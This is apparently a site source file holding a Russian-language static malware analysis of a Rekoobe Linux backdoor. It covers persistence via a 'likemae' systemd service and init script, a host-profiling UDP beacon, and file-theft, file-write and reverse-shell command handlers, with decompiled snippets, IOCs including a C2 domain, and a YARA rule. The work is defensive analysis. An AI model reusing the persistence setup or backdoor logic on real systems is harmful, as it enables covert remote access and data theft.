import { localPath } from "@/lib/config";
import { CodeBlock, Figure, type Article } from "@/components/ReportBody";

const article: Article = {
  title: "Rekoobe: статический анализ Linux-бэкдора",
  intro: (
    <p>Исследованный семпл Rekoobe пытается закрепиться в системе и устанавливает связь с удаленной стороной через исходящее TCP подключение. В коде обнаружены чтение и запись локальных файлов по команде и запуск интерактивной оболочки</p>
  ),
  sections: [
    {
      id: "findings",
      title: "Основные выводы",
      body: (
        <>
          <ul>
            <li>Образец выбирает между systemd и SysV init и пытается настроить автозапуск под именем <code>likemae</code></li>
            <li>Перед TCP-подключением семпл отправляет сведения об узле через UDP. Ответ может изменить адрес и порт назначения</li>
            <li>После начальной проверки соединения код различает три команды: отправку локального файла, запись полученных данных в файл и запуск <code>/bin/sh</code> через PTY</li>
          </ul>
        </>
      ),
    },
    {
      id: "sample",
      title: "Сведения об образце",
      body: (
        <>
          <table>
            <thead>
              <tr><th>Параметр</th><th>Значение</th></tr>
            </thead>
            <tbody>
              <tr><td>Файл</td><td><code>rekoobe.sample</code></td></tr>
              <tr><td>Формат</td><td>ELF x86-64, little-endian, статическая компоновка, stripped</td></tr>
              <tr><td>Тип ВПО</td><td>Linux-бэкдор</td></tr>
              <tr><td>Метод</td><td>Статический анализ с помощью <code>file</code>, <code>strings</code> и Ghidra</td></tr>
            </tbody>
          </table>
        </>
      ),
    },
    {
      id: "file",
      title: "Просмотр свойств через утилиту file",
      body: (
        <>
          <CodeBlock language="text">{`rekoobe.sample: ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux), statically linked, for GNU/Linux 2.6.18, BuildID[sha1]=20a7e6a740bce7ba9fbac0c84c955660366634d7, stripped`}</CodeBlock>
          <p>Вывод показал что это <strong>64-битный исполняемый файл</strong> <strong>формата ELF</strong> под архитектуру <strong>x86-64</strong> со <strong>статическим линкованием под линукс</strong>, также из файла <strong>удалена обычная таблица символов</strong> и <strong>возможно отладочная информация</strong></p>
        </>
      ),
    },
    {
      id: "strings",
      title: "Просмотр strings",
      body: (
        <>
          <p>В выводе были найдены интересные для анализа строки</p>
          <CodeBlock language="text">{`WantedBy=multi-user.target
systemctl enable likemae
/lib/systemd/system/likemae.service
ExecStart=/bin/bash -c /usr/bin/likemae`}</CodeBlock>
          <p>Настраивает <strong>автозапуск службы</strong> при загрузке системы. Виден <strong>путь к файлу описания службы</strong>. <strong>ExecStart</strong> задает какую <strong>команду выполнить при запуске служб</strong>. Можно предположить что семпл создает автозапуск вредоноса при загрузке системы с помощью службы. </p>
          <p>Исходя из полученного можно попытаться найти, где используются эти строки с помощью Defined Strings в Ghidra. <strong>Cross-reference указывает на 2 ссылки</strong> где обнаружена найденная строка</p>
          <Figure file="static-1.png" width={772} height={115}
            caption={"Рисунок 1. Перекрестные ссылки на путь к unit-файлу likemae.service в Ghidra"} />
        </>
      ),
    },
    {
      id: "persistence",
      title: "Закрепление в системе",
      body: (
        <>
          <h3>Выбор механизма автозапуска</h3>
          <p>Функция <code>likemae_autostart()</code> (<code>0x405890</code>) <strong>проверяет путь <code>/usr/lib/systemd</code> через <code>access()</code></strong> с режимом <code>F_OK</code>. <strong>При результате <code>0</code> она вызывает <code>systemd_autostart()</code>, при результате <code>-1</code> - <code>sysV_autostart()</code></strong>. Отсутствие каталога - одна из возможных причин ошибки проверки.</p>
          <CodeBlock language="c">{`if (access("/usr/lib/systemd", 0) == -1) {
    sysV_autostart();
} else {
    systemd_autostart();
}`}</CodeBlock>
          <h3>Закрепление через systemd</h3>
          <p>В ветке <code>systemd_autostart()</code> (<code>0x405695</code>) семпл <strong>проверяет каталог <code>/lib/systemd/system</code> и файл службы <code>likemae.service</code></strong>. Если проверка каталога успешна, а проверка файла возвращает <code>-1</code>, он пытается переместить свой исполняемый файл в <code>/usr/bin/likemae</code> и создать unit-файл <code>/lib/systemd/system/likemae.service</code>.</p>
          <CodeBlock language="ini">{`[Service]
ExecStart=/bin/bash -c /usr/bin/likemae

[Install]
WantedBy=multi-user.target`}</CodeBlock>
          <p>Семпл <strong>пытается включить автозапуск службы, перечитать конфигурацию systemd и запустить службу</strong>. Результаты этих команд код не проверяет.</p>
          <h3>Закрепление через SysV init</h3>
          <p>В ветке <code>sysV_autostart()</code> (<code>0x405510</code>) семпл также <strong>пытается переместить исполняемый файл в <code>/usr/bin/likemae</code></strong>. Для автозапуска он пытается создать скрипт <code>/etc/init.d/likemae</code>, который запускает этот файл:</p>
          <CodeBlock language="bash">{`#!/bin/bash
#chkconfig: 2345 80 90
#description:likemae

/usr/bin/likemae`}</CodeBlock>
          <p>Затем код пытается зарегистрировать скрипт в автозапуске</p>
        </>
      ),
    },
    {
      id: "initialization",
      title: "Функция начальной инициализации",
      body: (
        <>
          <p>Выполняет уже проанализируемую функцию <code>likemae_autostart()</code> а также несколько новых заполняющие данные в памяти их я опишу ниже. Функция вызывает <code>malloc(0x400)</code>, запрашивая 1024 байта в куче, и сохраняет результат в <code>DAT_006d1410</code>. Затем она <strong>инициализирует генератор псевдослучайных чисел</strong> значением из <code>time(0)</code> и <strong>вычисляет начальный порт назначения для последующего TCP-подключения</strong>.</p>
          <CodeBlock language="c">{`DAT_006d1410 = malloc(0x400);
uVar2 = time(0);
seed_prng(uVar2);
iVar1 = prng_next();
remote_port = iVar1 % 0x2711 + 50000;`}</CodeBlock>
          <h3>Получение переменных окружения и hostname компьютера</h3>
          <p>Функция <strong>ищет значение переменной окружения <code>USER</code></strong>. По адресу <code>DAT_004a1a83</code> лежит строка <code>"USER"</code>, которую передают в функцию поиска. Затем <strong><code>uname()</code> заполняет структуру <code>utsname</code></strong>, и при успехе <strong>код копирует строку <code>nodename</code></strong>, которая начинается со смещения <code>+65</code> от начала структуры.</p>
          <Figure file="static-2.png" width={275} height={75}
            caption={"Рисунок 2. Чтение переменной окружения USER и вызов uname()"} />
          <Figure file="static-3.png" width={331} height={56}
            caption={"Рисунок 3. Копирование строки nodename в буфер и сохранение указателя через выходной параметр"} />
          <h3>Получение MAC-адреса</h3>
          <p><strong>Создается сокет и вызываются 2 syscall <code>ioctl</code></strong> которые получают список интерфейса (<code>0x8912</code>) и аппаратный адрес указанного интерфейса (<code>0x8927</code>). <strong>Передаются 6 значений</strong> в формирующий вызов. Формат <code>%02X:%02X:%02X:%02X:%02X:%02X</code> превращает шесть байтов в строку вида <code>AA:BB:CC:DD:EE:FF</code>, которая занимает 18 байт вместе с завершающим нулем</p>
          <Figure file="static-4.png" width={424} height={290}
            caption={"Рисунок 4. Запросы ioctl для получения сведений об интерфейсе и преобразование MAC-адреса в строку"} />
        </>
      ),
    },
    {
      id: "process",
      title: "Подготовка процесса к фоновой работе",
      body: (
        <>
          <h3>Изменение <code>argv[0]</code> на <code>/bin/bash</code></h3>
          <p><strong>Семпл перезаписывает строку, на которую указывает <code>argv[0]</code>, значением <code>/bin/bash</code></strong>. Сам указатель остается прежним. Последняя 16-битная запись <code>0x0068</code> на x86-64 дает байты <code>68 00</code>: букву <code>h</code> и завершающий <code>'\0'</code></p>
          <Figure file="static-5.png" width={256} height={91}
            caption={"Рисунок 5. Перезапись строки argv[0] байтами /bin/bash и завершающим нулем"} />
          <h3>Создание дочернего процесса и новой сессии</h3>
          <p>После создания дочернего процесса только ветка, в которой вызов возвращает <code>0</code>, доходит до <code>setsid()</code>. При успехе <strong>потомок становится лидером новой сессии и новой группы процессов</strong></p>
          <CodeBlock language="c">{`iVar3 = fork();
/* ... */
if ((-1 < iVar3) && (uVar4 = 0, iVar3 == 0)) {
    iVar3 = setsid();
    /* ... */
}`}</CodeBlock>
          <h3>Закрытие унаследованных дескрипторов</h3>
          <p>После успешного <code>setsid()</code> <strong>потомок пытается закрыть дескрипторы с <code>0</code> по <code>1023</code> включительно</strong>. Цикл делает 1024 вызова <code>close()</code></p>
          <CodeBlock language="c">{`iVar7 = 0;
do {
    close(iVar7);
    iVar7 = iVar7 + 1;
} while (iVar7 != 0x400);`}</CodeBlock>
        </>
      ),
    },
    {
      id: "network",
      title: "Сетевое взаимодействие",
      body: (
        <>
          <h3>UDP-обмен и обновление адреса и порта назначения</h3>
          <p><strong>Образец формирует сообщение</strong> со значением переменной окружения <code>USER</code>, именем узла, MAC-адресом и текущим адресом назначения в виде <code>хост:порт</code>.</p>
          <Figure file="static-6.png" width={449} height={74}
            caption={"Рисунок 6. Формирование UDP-сообщения со сведениями об узле и текущим адресом назначения"} />
          <p>Затем он <strong>пытается отправить сообщение через UDP на порт <code>10010</code></strong>. Для приема ответа устанавливается тайм-аут в 5 секунд.</p>
          <CodeBlock language="c">{`local_436 = 0x1a27;
local_448 = 5;
local_440 = 0;
iVar3 = setsockopt(iVar2, 1, 0x14, &local_448, 0x10);`}</CodeBlock>
          <CodeBlock language="c">{`sendto(iVar2, buffer_1200, ~uVar8, 0);
/* ... */
iVar3 = recvfrom(iVar2, local_428, 0x400, 0);
close(iVar2);`}</CodeBlock>
          <p>После возврата из <code>recvfrom()</code> <strong>образец закрывает UDP-сокет независимо от результата</strong> приема. Если <code>recvfrom()</code> завершился без ошибки и первый байт ответа - символ <code>1</code> (<code>0x31</code>), семпл <strong>пытается извлечь новый адрес узла и номер порта</strong>. При обновлении эти значения используются для следующей попытки TCP-подключения.</p>
          <h3>Исходящее TCP-подключение</h3>
          <p>После попытки UDP-обмена семпл <strong>создает TCP-сокет, разрешает текущее имя узла и пытается подключиться к нему через <code>connect()</code></strong>. Порт назначения берется из <code>remote_port</code> и записывается в <code>sockaddr_in</code> в сетевом порядке байтов. При ошибке подключения образец закрывает сокет и повторяет попытку.</p>
          <CodeBlock language="c">{`iVar3 = socket(2, 1, 0);
/* ... */
local_46 = remote_port >> 8 | remote_port << 8;
local_48 = 2;
iVar7 = connect(iVar3, &local_48, 0x10);`}</CodeBlock>
          <h3>Начальная проверка соединения</h3>
          <p>После установления TCP-соединения <strong>обработчик ставит таймер на 3 секунды и выполняет начальную проверку обмена</strong>. Если <code>FUN_00400bc1</code> возвращает <code>1</code>, обработчик <strong>отменяет таймер вызовом <code>alarm(0)</code></strong> и переходит к приему следующего сообщения. Если прием успешен и полезная нагрузка составляет ровно один байт, <strong>образец использует этот байт как код команды</strong></p>
          <CodeBlock language="c">{`alarm(3);
iVar7 = FUN_00400bc1(iVar3, /* ... */);
if (iVar7 == 1) {
    alarm(0);
    /* ... */
}`}</CodeBlock>
        </>
      ),
    },
    {
      id: "commands",
      title: "Обработка команд",
      body: (
        <>
          <h3><code>0x01</code> - чтение и отправка локального файла</h3>
          <p><code>FUN_004005c0</code> <strong>принимает сообщение из сокета</strong> и при успехе копирует его обработанное содержимое в <code>DAT_006d1420</code>. Образец добавляет завершающий нулевой байт и <strong>передает полученный от удаленной стороны путь в <code>open()</code></strong>. После успешного открытия он <strong>читает файл порциями через <code>read()</code> в тот же буфер</strong>. <code>FUN_004008c3</code> пытается отправить каждую порцию обратно по тому же сокету. Цикл заканчивается при достижении конца файла, ошибке чтения или ошибке отправки</p>
          <CodeBlock language="c">{`iVar1 = open(&DAT_006d1420,0);
/* ... */
local_1c[0] = read(iVar1,&DAT_006d1420,0x1000);
/* ... */
iVar2 = FUN_004008c3(param_1 & 0xffffffff,&DAT_006d1420,local_1c[0]);`}</CodeBlock>
          <h3><code>0x02</code> - прием данных и запись в локальный файл</h3>
          <p>Семпл <strong>получает путь по сокету и передает его в <code>creat()</code></strong>. При успешном вызове <strong>файл создается</strong>, если его не было. <strong>Если файл уже существовал, его длина сбрасывается до нуля</strong>. Затем образец принимает порции данных по тому же сокету и <strong>записывает их в открытый файл через <code>write()</code></strong>. Цикл заканчивается, если очередной прием не удался или порция была записана не полностью</p>
          <CodeBlock language="c">{`iVar2 = creat(&DAT_006d1420,0x1a4);
/* ... */
iVar3 = FUN_004005c0(param_1 & 0xffffffff,&DAT_006d1420,&local_1c);
/* ... */
lVar4 = write(iVar2,&DAT_006d1420,(long)local_1c);`}</CodeBlock>
          <h3><code>0x03</code> - запуск удаленной оболочки через PTY</h3>
          <p>Семпл <strong>открывает псевдотерминал (PTY) и создает дочерний процесс</strong>. Потомок подключает стандартный <strong>ввод, вывод и поток ошибок к slave PTY</strong> и пытается запустить <code>/bin/sh</code> через <code>execve()</code>. Родитель передает <strong>входные данные из сокета в master PTY</strong>, а вывод оболочки отправляет обратно по сокету. Если запуск успешен, удаленная сторона может взаимодействовать с оболочкой как с терминалом</p>
          <Figure file="static-7.png" width={446} height={682}
            caption={"Рисунок 7. Ветка потомка: подключение стандартных потоков к slave PTY и попытка запуска /bin/sh"} />
        </>
      ),
    },
    {
      id: "ioc",
      title: "Индикаторы компрометации (IOC)",
      body: (
        <>
          <table className="indicators">
            <thead>
              <tr><th>Что искать</th><th>Где искать</th><th>Что установлено</th></tr>
            </thead>
            <tbody>
              <tr><td data-label="Что искать"><code>337674d6349c21d3c66a4245c82cb454fea1c4e9c9d6e3578634804793e3a6d6</code></td><td data-label="Где искать">Файлы на диске</td><td data-label="Что установлено">SHA-256 исследованного файла.</td></tr>
              <tr><td data-label="Что искать"><code>/usr/bin/likemae</code></td><td data-label="Где искать">Файловая система</td><td data-label="Что установлено">Путь, куда образец пытается переместить свой файл.</td></tr>
              <tr><td data-label="Что искать"><code>/lib/systemd/system/likemae.service</code> и <code>/etc/init.d/likemae</code></td><td data-label="Где искать">Конфигурация автозапуска</td><td data-label="Что установлено">Пути, по которым образец пытается создать службу или скрипт.</td></tr>
              <tr><td data-label="Что искать"><code>c.linux-hosts.com</code>, UDP-порт <code>10010</code></td><td data-label="Где искать">DNS-запросы и сетевые журналы</td><td data-label="Что установлено">Имя и порт назначения, обнаруженные в коде.</td></tr>
            </tbody>
          </table>
          <p><em>Индикаторы извлечены при статическом анализе</em></p>
        </>
      ),
    },
    {
      id: "yara",
      title: "YARA-детект",
      body: (
        <>
          <p>Правило <code>Rekoobe_Likemae</code> срабатывает, если в одном файле найдены обе строки, связанные с автозапуском <code>likemae</code>.</p>
          <CodeBlock language="yara">{`rule Rekoobe_Likemae {
    strings:
        $enable_service = "systemctl enable likemae"
        $exec_start = "ExecStart=/bin/bash -c /usr/bin/likemae"

    condition:
        $enable_service and $exec_start
}`}</CodeBlock>
          <p>Проверка в Debian 11 с YARA 4.0.5. Для <code>./rekoobe.sample</code> получено совпадение. Для контрольного файла <code>/bin/ls</code> вывод был пустым.</p>
          <CodeBlock language="text">{`Rekoobe_Likemae ./rekoobe.sample`}</CodeBlock>
          <p><a href={localPath("/rekoobe/rekoobe-static.pdf")}>Скачать статический отчет в PDF</a></p>
        </>
      ),
    },
    {
      id: "conclusion",
      title: "Заключение и ограничения",
      body: (
        <>
          <p>Семпл Rekoobe связывает закрепление в системе с удаленным доступом: после запуска образец готовит исходящее соединение, а обработчики команд дают удаленной стороне доступ к файлам и оболочке в пределах прав процесса. Для поиска следов полезно сопоставлять хеш образца с путями автозапуска и сетевыми признаками из таблицы.</p>
          <p>Выводы основаны на статическом анализе одного образца. Успешная установка службы, разрешение домена, сетевой обмен и выполнение команд при запуске не проверялись. Точные имена отдельных библиотечных оберток остаются рабочими гипотезами.</p>
        </>
      ),
    },
  ],
};

export default article;
